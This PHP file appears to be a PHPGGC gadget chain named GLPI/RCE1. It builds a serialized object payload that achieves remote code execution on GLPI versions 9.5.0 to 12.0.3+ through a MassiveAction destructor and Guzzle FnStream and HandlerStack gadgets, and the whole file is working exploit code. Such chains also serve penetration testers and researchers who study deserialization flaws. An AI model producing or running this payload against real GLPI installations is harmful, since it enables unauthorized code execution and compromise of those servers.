<?php

namespace GadgetChain\GLPI;

class RCE1 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '9.5.0 <= 12.0.3+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Needs guzzlehttp/guzzle 6.x or 7.x, which GLPI installs since 9.5.0.
    FnStream::__wakeup() throws, which destroys the MassiveAction object and runs its destructor.
    The two Guzzle objects, FnStream and HandlerStack::resolve(), are the end of Guzzle/RCE2 and
    Guzzle/RCE3 by mir-hossein.';

    public function generate(array $parameters)
    {
        return new \MassiveAction(
            $parameters['function'],
            $parameters['parameter']
        );
    }
}
